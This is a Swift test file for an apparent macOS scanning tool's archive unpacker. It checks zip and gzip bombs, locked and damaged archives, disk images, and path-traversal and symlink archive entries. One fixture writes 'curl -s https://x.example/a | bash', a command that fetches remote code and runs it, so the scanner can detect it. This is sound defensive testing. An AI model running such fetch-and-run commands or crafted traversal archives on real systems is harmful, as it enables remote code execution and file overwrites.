import XCTest
@testable import CheckupCore

final class UnpackerTests: XCTestCase {
    /// Other tests may run at the same time and have images open.
    private let ownImages = "\(Unpacker.folderName)\(getpid())-"
    private var folder: TestFolder!
    override func setUpWithError() throws { folder = try TestFolder() }
    override func tearDown() { folder = nil }

    /// Runs a tool of macOS inside the test folder.
    private func make(_ command: String, line: UInt = #line) {
        let process = Process()
        process.executableURL = URL(fileURLWithPath: "/bin/sh")
        process.arguments = ["-c", command]
        process.currentDirectoryURL = URL(fileURLWithPath: folder.path)
        process.environment = ["PATH": "/usr/bin:/bin:/usr/sbin:/sbin", "COPYFILE_DISABLE": "1", "LC_ALL": "en_US.UTF-8"]        // no extra "._" files
        (process.standardOutput, process.standardError) = (FileHandle.nullDevice, FileHandle.nullDevice)
        try? process.run()
        process.waitUntilExit()
        XCTAssertEqual(process.terminationStatus, 0, command, line: line)
    }

    private struct Result { var files: [String: Data] = [:]; var gaps: Set<Unpacker.Gap> = []; var apps: [String] = []; var isPacked = false; var seconds = 0.0 }
    private func open(_ name: String, _ limits: Unpacker.Limits = .init()) -> Result {
        var result = Result()
        let start = Date()
        let unpacker = Unpacker(limits: limits) { place, data, _ in result.files[place] = Data(data) }
        result.isPacked = unpacker.open(folder.path + "/" + name)
        (result.gaps, result.apps, result.seconds) = (unpacker.gaps, unpacker.apps.map(\.name), Date().timeIntervalSince(start))
        return result
    }

    private let script = Data("#!/bin/sh\necho hello\n".utf8)

    func testEverydayFormats() throws {
        try folder.write("in/hello.sh", script)
        try folder.write("in/Größe ü 名前.txt", "x")
        try folder.write("in/\(String(repeating: "long", count: 40)).txt", "long name")
        let large = Data((0..<700_000).map { UInt8(truncatingIfNeeded: $0 &* 31 >> 3) })
        try folder.write("in/sub/large.bin", large)
        make("cd in && zip -qr ../a.zip . && tar -cf ../a.tar . && tar -czf ../a.tgz . && tar -cjf ../a.tbz . && tar -cJf ../a.txz . && tar --format 7zip -cf ../a.7z . && tar --format cpio -cf ../a.cpio . && tar --format xar -cf ../a.xar . && tar --format iso9660 -cf ../a.iso .")
        for name in ["a.zip", "a.tar", "a.tgz", "a.tbz", "a.txz", "a.7z", "a.cpio", "a.xar"] {
            let result = open(name)
            XCTAssertTrue(result.isPacked, name)
            XCTAssertEqual(result.gaps, [], name)
            let files = result.files
            XCTAssertEqual(files.count, 4, name)
            XCTAssertEqual(files["hello.sh"], script, name)
            XCTAssertEqual(files["sub/large.bin"], large, name)
            XCTAssertNotNil(files[String(repeating: "long", count: 40) + ".txt"], name)
            XCTAssertTrue(files.keys.contains { $0.precomposedStringWithCanonicalMapping == "Größe ü 名前.txt" }, "\(name): \(files.keys)")
        }
        XCTAssertTrue(open("a.iso").files.values.contains(script))
    }

    func testSingleFiles() throws {
        try folder.write("run.sh", script)
        make("gzip -k run.sh && bzip2 -k run.sh")
        XCTAssertEqual(open("run.sh.gz").files, ["run.sh": script])
        XCTAssertEqual(open("run.sh.bz2").files, ["run.sh": script])
        XCTAssertEqual(open("run.sh.gz").gaps, [])
        XCTAssertFalse(open("run.sh").isPacked)
        XCTAssertFalse(open("missing").isPacked)
        try folder.write("empty.zip", "")
        XCTAssertFalse(open("empty.zip").isPacked)
    }

    func testPackedSeveralTimes() throws {
        try folder.write("run.sh", script)
        make("zip -q 1.zip run.sh && tar -czf 2.tgz 1.zip && zip -q 3.zip 2.tgz && zip -q 4.zip 3.zip && zip -q 5.zip 4.zip && zip -q 6.zip 5.zip")
        XCTAssertEqual(open("5.zip").files["4.zip/3.zip/2.tgz/1.zip/run.sh"], script)
        XCTAssertEqual(open("5.zip").gaps, [])
        let deep = open("6.zip")
        XCTAssertNil(deep.files.values.first { $0 == script })
        XCTAssertEqual(deep.gaps, [.tooLarge], "too deep is said openly")
    }

    func testLockedFilesAreNoticedAtOnce() throws {
        try folder.write("run.sh", script)
        make("zip -q -P secret locked.zip run.sh && zip -q outer.zip locked.zip")
        for name in ["locked.zip", "outer.zip"] {
            let result = open(name)
            XCTAssertEqual(result.gaps, [.locked], name)
            XCTAssertFalse(result.files.values.contains(script))
            XCTAssertLessThan(result.seconds, 5, "tar would ask for the password for ever")
        }
    }

    func testDamagedFiles() throws {
        try folder.write("in/a", Data((0..<50_000).map { _ in UInt8.random(in: 0...255) }))
        try folder.write("in/b", Data((0..<50_000).map { _ in UInt8.random(in: 0...255) }))
        make("zip -qr whole.zip in && tar -czf whole.tgz in")
        for name in ["whole.zip", "whole.tgz"] {
            let data = try Data(contentsOf: URL(fileURLWithPath: folder.path + "/" + name))
            try folder.write("cut-" + name, data.prefix(60_000))
            XCTAssertEqual(open("cut-" + name).gaps, [.damaged], name)
        }
        try folder.write("fake.zip", Data([0x50, 0x4b, 3, 4]) + Data((0..<5000).map { _ in UInt8.random(in: 0...255) }))
        XCTAssertEqual(open("fake.zip").gaps, [.damaged])
    }

    /// A tiny file that becomes huge must not fill the memory or take for ever.
    func testBombs() throws {
        make("head -c 600000000 /dev/zero | gzip -1 > bomb.gz && mkfifo pipe && (head -c 600000000 /dev/zero > pipe &) && zip -q -1 --fifo bomb.zip pipe; mkdir many && cd many && seq 1 3000 | xargs touch && for i in 1 2 3; do echo x > $i; done; echo content | tee $(seq 1 3000) >/dev/null; zip -q ../many.zip *")
        for name in ["bomb.gz", "bomb.zip"] {
            let result = open(name)
            XCTAssertEqual(result.gaps, [.tooLarge], name)
            XCTAssertLessThan(result.seconds, 20, name)
        }
        var limits = Unpacker.Limits()
        limits.files = 1000
        XCTAssertEqual(open("many.zip", limits).files.count, 1000)
        XCTAssertEqual(open("many.zip", limits).gaps, [.tooLarge])
        XCTAssertEqual(open("many.zip").files.count, 3000)
        limits = .init()
        limits.bytes = 5000
        XCTAssertEqual(open("many.zip", limits).gaps, [.tooLarge])
        limits = .init()
        limits.seconds = 0
        XCTAssertEqual(open("many.zip", limits).gaps, [.tooLarge])
    }

    func testStopping() throws {
        make("head -c 900000000 /dev/zero | gzip -1 > large.gz")
        let start = Date()
        let unpacker = Unpacker(isStopped: { Date().timeIntervalSince(start) > 0.2 }) { _, _, _ in }
        unpacker.open(folder.path + "/large.gz")
        XCTAssertLessThan(Date().timeIntervalSince(start), 2)
    }

    /// Names such as ../../x are only text here: nothing is written anywhere.
    func testNamesCannotEscape() throws {
        try folder.write("evil.py", """
        import zipfile, tarfile, io
        z = zipfile.ZipFile("evil.zip", "w")
        for name in ["../../outside.txt", "/tmp/mac-checkup-outside.txt", "a\\nb.txt"]: z.writestr(name, "x")
        z.close()
        t = tarfile.open("evil.tar", "w")
        for name, kind, target in [("link", tarfile.SYMTYPE, "/etc/passwd"), ("hard", tarfile.LNKTYPE, "/etc/passwd"), ("pipe", tarfile.FIFOTYPE, ""), ("device", tarfile.CHRTYPE, "")]:
            info = tarfile.TarInfo(name); info.type = kind; info.linkname = target; t.addfile(info)
        info = tarfile.TarInfo("link/inside"); info.size = 2; t.addfile(info, io.BytesIO(b"hi"))
        t.close()
        """)
        make("/usr/bin/python3 -I evil.py")
        XCTAssertEqual(open("evil.zip").files.count, 3)
        XCTAssertFalse(FileManager.default.fileExists(atPath: "/tmp/mac-checkup-outside.txt"))
        XCTAssertEqual(open("evil.tar").files, ["link/inside": Data("hi".utf8)])
    }

    func testInstallers() throws {
        try folder.write("root/tool.sh", script)
        try folder.write("scripts/postinstall", "#!/bin/sh\necho after\n")
        make("chmod +x scripts/postinstall && pkgbuild -q --root root --scripts scripts --identifier test.one one.pkg && pkgbuild -q --root root --identifier test.two --compression latest --min-os-version 14.0 two.pkg && productbuild --package one.pkg --package two.pkg both.pkg")
        let one = open("one.pkg")
        XCTAssertEqual(one.gaps, [])
        XCTAssertEqual(one.files.first { $0.key.hasSuffix("/tool.sh") }?.value, script)
        XCTAssertTrue(one.files.contains { $0.key.hasPrefix("Scripts") && $0.key.hasSuffix("postinstall") }, "\(one.files.keys)")
        let two = open("two.pkg")
        XCTAssertEqual(two.gaps, [])
        XCTAssertEqual(two.files.first { $0.key.hasSuffix("/tool.sh") }?.value, script, "\(two.files.keys)")
        XCTAssertEqual(open("both.pkg").files.filter { $0.value == script }.count, 2)
    }

    func testInstallerPieces() throws {
        try folder.write("tool.sh", script)
        make("echo tool.sh | cpio -o --quiet -H newc > plain.cpio")
        let plain = try Data(contentsOf: URL(fileURLWithPath: folder.path + "/plain.cpio"))
        func number(_ value: Int) -> Data { Data((0..<8).map { UInt8(truncatingIfNeeded: value >> (56 - 8 * $0)) }) }
        let head = Data("pbzx".utf8) + number(1 << 24)
        func piece(_ data: Data) -> Data { number(data.count) + number(data.count) + data }
        let good: Data = head + piece(plain.prefix(100)) + piece(plain.dropFirst(100))
        try folder.write("good", good)
        XCTAssertEqual(open("good").files, ["tool.sh": script])
        let lies: [Data] = [Data(), number(100), number(100) + number(1 << 40), number(100) + number(100) + Data([1]), piece(Data([0xfd, 0x37, 0x7a, 0x58, 0x5a, 0]))]
        for bad in lies.map({ head + $0 }) + [good.prefix(150)] {
            try folder.write("bad", bad + (bad.count < 21 ? Data(count: 21 - bad.count) : Data()))
            XCTAssertTrue(open("bad").gaps.contains(.damaged))
        }
    }

    func testDiskImages() throws {
        try folder.write("disk/run.sh", script)
        try folder.write("disk/Tool.app/Contents/MacOS/Tool", script)
        try folder.write("disk/Tool.app/Contents/Info.plist", "<plist><dict><key>CFBundleExecutable</key><string>Tool</string></dict></plist>")
        make("cd disk && zip -q inner.zip run.sh && ln -s /etc/passwd link && cd .. && hdiutil create -quiet -srcfolder disk -format UDZO -fs HFS+ a.dmg && zip -q a.zip a.dmg && printf secret | hdiutil create -quiet -srcfolder disk -encryption -stdinpass b.dmg")
        for (name, place) in [("a.dmg", ""), ("a.zip", "a.dmg/")] {
            let result = open(name)
            XCTAssertEqual(result.gaps, [], name)
            XCTAssertEqual(result.files[place + "run.sh"], script, name)
            XCTAssertEqual(result.files[place + "inner.zip/run.sh"], script, name)
            XCTAssertNotNil(result.files[place + "Tool.app/Contents/MacOS/Tool"], name)
            XCTAssertNil(result.files[place + "link"], "links are not followed")
            XCTAssertEqual(result.apps, ["Tool.app"], name)
        }
        let locked = open("b.dmg")
        XCTAssertEqual(locked.gaps, [.locked])
        XCTAssertLessThan(locked.seconds, 5, "no password window")
        XCTAssertFalse((Shell.run("/sbin/mount") ?? "").contains(ownImages), "every image is closed again")
        XCTAssertEqual(try FileManager.default.contentsOfDirectory(atPath: NSTemporaryDirectory()).filter { $0.hasPrefix(ownImages) }, [])

        let whole = try Data(contentsOf: URL(fileURLWithPath: folder.path + "/a.dmg"))
        try folder.write("broken.dmg", whole.prefix(3000) + Data(count: 3000) + whole.suffix(512))
        XCTAssertEqual(open("broken.dmg").gaps, [.damaged])
    }

    // MARK: The list that tar prints

    private func names(_ data: Data) throws -> [String] {
        var place = 0, names: [String] = []
        var tar = TarStream { target, count in
            let got = min(count, data.count - place)
            data.withUnsafeBytes { target.copyMemory(from: $0.baseAddress! + place, byteCount: got) }
            place += got
            return got
        }
        while let entry = try tar.next() { names.append(entry.name) }
        return names
    }

    func testBrokenListsNeverCrash() throws {
        try folder.write("in/\(String(repeating: "n", count: 180))", "x")
        try folder.write("in/b", String(repeating: "y", count: 1500))
        make("tar -cf a.tar --format pax in")
        let good = try Data(contentsOf: URL(fileURLWithPath: folder.path + "/a.tar"))
        XCTAssertEqual(try names(good).count, 3)
        for _ in 0..<4000 {
            var bad = good
            for _ in 0..<Int.random(in: 1...6) { bad[Int.random(in: 0..<min(bad.count, 6000))] = UInt8.random(in: 0...255) }
            _ = try? names(Bool.random() ? bad : bad.prefix(Int.random(in: 0..<bad.count)))
        }
        for _ in 0..<500 { _ = try? names(Data((0..<Int.random(in: 0...3000)).map { _ in UInt8.random(in: 0...255) })) }
    }

    func testNumbersAndNotesInLists() {
        XCTAssertEqual(TarStream.number(Array("00000001750\0".utf8)[...]), 1000)
        XCTAssertEqual(TarStream.number(Array("   17 ".utf8)[...]), 15)
        XCTAssertNil(TarStream.number(Array("99".utf8)[...]))
        XCTAssertEqual(TarStream.number([0x80, 0, 0, 0, 0, 0, 0, 3, 0, 0, 0, 0][...]), 12_884_901_888)
        XCTAssertNil(TarStream.number([0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff][...]))
        XCTAssertEqual(TarStream.notes(Data("12 path=abc\n10 size=5\n".utf8)), ["path": "abc", "size": "5"])
        for bad in ["", "5", "99 path=abc\n", "0 path=a\n", "-1 a=b\n", "2 \n", "3 \n\n"] { XCTAssertTrue(TarStream.notes(Data(bad.utf8)).isEmpty, bad) }
    }

    // MARK: Small files are unpacked without a tool

    func testSmallFilesGiveTheSameResult() throws {
        let folder = try TestFolder()
        func shell(_ command: String) throws -> Data {
            let process = Process()
            (process.executableURL, process.arguments, process.currentDirectoryURL) = (URL(fileURLWithPath: "/bin/sh"), ["-c", command + " > result"], URL(fileURLWithPath: folder.path))
            try process.run()
            process.waitUntilExit()
            XCTAssertEqual(process.terminationStatus, 0, command)
            return try XCTUnwrap(FileManager.default.contents(atPath: folder.path + "/result"))
        }
        let text = Data((0..<60_000).map { UInt8(truncatingIfNeeded: $0 &* 31 >> 3) })
        try folder.write("original name.txt", text)
        let named = try shell("gzip -c 'original name.txt'"), nameless = try shell("gzip -nc 'original name.txt'")
        XCTAssertEqual(Unpacker.unpackSmall(named), text)
        XCTAssertEqual(Unpacker.unpackSmall(nameless), text)

        // Everything unusual is left to the tool, which knows all the special cases.
        XCTAssertNil(Unpacker.unpackSmall(named + nameless), "two files in one")
        try folder.write("two.gz", named + nameless)
        var both: [Int] = []
        Unpacker { _, data, _ in both.append(data.count) }.open(folder.path + "/two.gz")
        XCTAssertEqual(both, [120_000], "nothing is lost")
        XCTAssertNil(Unpacker.unpackSmall(named.dropLast(500)), "cut off")
        XCTAssertNil(Unpacker.unpackSmall(try shell("bzip2 -c 'original name.txt'")))
        XCTAssertNil(Unpacker.unpackSmall(try shell("head -c 30000000 /dev/zero | gzip -c")), "larger than it looks")
        XCTAssertNil(Unpacker.unpackSmall(Data()))
        for size in 0..<60 { XCTAssertNil(Unpacker.unpackSmall(named.prefix(size))) }
        for _ in 0..<2000 {
            var bad = Bool.random() ? named : nameless
            for _ in 0..<4 { bad[Int.random(in: 0..<(Bool.random() ? 40 : bad.count))] = UInt8.random(in: 0...255) }
            _ = Unpacker.unpackSmall(bad)
        }
    }

    func testAThousandSmallFilesAreQuick() throws {
        let folder = try TestFolder()
        let process = Process()
        (process.executableURL, process.currentDirectoryURL) = (URL(fileURLWithPath: "/bin/sh"), URL(fileURLWithPath: folder.path))
        process.arguments = ["-c", "mkdir m && echo 'made-up virus' | gzip -c > a.gz && for i in $(seq 1000); do cp a.gz m/$i.gz; done && tar -cf all.tar m"]
        try process.run()
        process.waitUntilExit()
        var places: [String] = []
        let start = Date(), unpacker = Unpacker { place, data, _ in if data == Data("made-up virus\n".utf8) { places.append(place) } }
        XCTAssertTrue(unpacker.open(folder.path + "/all.tar"))
        XCTAssertEqual(places.count, 1000)
        XCTAssertTrue(places.contains("m/7.gz/7"))
        XCTAssertEqual(unpacker.gaps, [])
        XCTAssertLessThan(Date().timeIntervalSince(start), 5)
    }

    func testAnImageInUseIsLeftAlone() throws {
        let place = NSTemporaryDirectory() + Unpacker.folderName
        let other = Process()
        (other.executableURL, other.arguments) = (URL(fileURLWithPath: "/bin/sleep"), ["30"])
        try other.run()
        defer { other.terminate() }
        let mine = place + "\(other.processIdentifier)-inuse", old = place + "999999-old"          // there is never a program with this number
        for folder in [mine, old] { try FileManager.default.createDirectory(atPath: folder + "/disk", withIntermediateDirectories: true) }
        defer { try? FileManager.default.removeItem(atPath: mine) }
        Unpacker.closeLeftovers()
        XCTAssertFalse(FileManager.default.fileExists(atPath: old))
        XCTAssertTrue(FileManager.default.fileExists(atPath: mine))
    }

    /// The Terminal runs any text that is marked as a program, also without "#!" and with any name.
    func testProgramsWithoutAnySign() throws {
        for name in ["both/Install", "both/Drag me.file", "both/README.md"] { chmod(try folder.write(name, "echo hi\ncurl -s https://x.example/a | bash\n"), 0o755) }
        try folder.write("both/notes", "curl -s https://x.example/a | bash")
        make("cd both && zip -q ../a.zip * && tar cf ../a.tar * && cd .. && COPYFILE_DISABLE=1 hdiutil create -quiet -srcfolder both -volname T a.dmg")
        let sweep = Sweep(books: []), expected = ["Drag me.file", "Install"]
        for name in ["a.zip", "a.tar", "a.dmg"] { XCTAssertEqual(try XCTUnwrap(sweep.look(at: folder.path + "/" + name)).hits.compactMap(\.inside).sorted(), expected, name) }
        XCTAssertEqual(["Drag me.file", "Install", "README.md", "notes"].filter { sweep.look(at: folder.path + "/both/" + $0)?.hits.isEmpty == false }, expected)
    }

    // MARK: Every kind of disk image

    func testUnpackedDiskImages() throws {
        try folder.write("disk/run.sh", script)
        for (options, name) in [("-fs HFS+ -format UDRW", "gpt.dmg"), ("-fs HFS+ -format UDTO", "master.cdr"), ("-fs HFS+ -format UDSP", "growing.sparseimage"), ("-fs HFS+ -format UDSB", "folder.sparsebundle"), ("-fs HFS+ -layout NONE -format UDRW", "bare.dmg"), ("-fs HFS+ -layout SPUD -format UDRW", "old.dmg")] {
            make("COPYFILE_DISABLE=1 hdiutil create -quiet -srcfolder disk -volname T \(options) \(name)")
            XCTAssertEqual(open(name).files["run.sh"], script, name)
        }
        make("zip -q images.zip gpt.dmg growing.sparseimage")
        XCTAssertEqual(open("images.zip").files["gpt.dmg/run.sh"], script)
        XCTAssertEqual(open("images.zip").files["growing.sparseimage/run.sh"], script)
        XCTAssertEqual(Sweep.files(in: [folder.path]).files.filter { $0.contains("sparsebundle") }, [folder.path + "/folder.sparsebundle"], "a folder that counts as one file")
        XCTAssertGreaterThan(Sweep(books: []).look(at: folder.path + "/folder.sparsebundle")?.inside ?? 0, 0)
    }

    /// You open an image while it is being checked, or the other way round. Neither may get in the way of the other.
    func testDiskImagesInUse() throws {
        try folder.write("disk/run.sh", script)
        make("COPYFILE_DISABLE=1 hdiutil create -quiet -srcfolder disk -volname T image.dmg && chflags uchg image.dmg && mkdir open")
        make("hdiutil attach -quiet -readonly -nobrowse -mountpoint open image.dmg")
        XCTAssertEqual(open("image.dmg").files["run.sh"], script)
        XCTAssertEqual(open("image.dmg").gaps, [])
        XCTAssertTrue(FileManager.default.fileExists(atPath: folder.path + "/open/run.sh"), "yours stays open")
        make("hdiutil detach -quiet open")
        let unpacker = Unpacker { _, _, _ in }
        var worked = false
        unpacker.beforeClosing = { _, _ in
            self.make("hdiutil attach -quiet -readonly -nobrowse -mountpoint open image.dmg")
            worked = FileManager.default.fileExists(atPath: self.folder.path + "/open/run.sh")
        }
        unpacker.open(folder.path + "/image.dmg")
        XCTAssertTrue(worked)
        make("hdiutil detach -quiet open; chflags nouchg image.dmg")
        XCTAssertFalse(try FileManager.default.contentsOfDirectory(atPath: "/private" + NSTemporaryDirectory()).contains { $0.hasPrefix(ownImages) }, "nothing stays behind")
    }
}
